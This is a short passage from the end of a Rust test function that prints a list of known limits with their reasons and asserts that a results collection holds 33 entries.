    for (id, why) in KNOWN_LIMITS {
        println!("known limit {id}: {why}");
    }
    assert_eq!(results.len(), 33);
    Ok(())
}
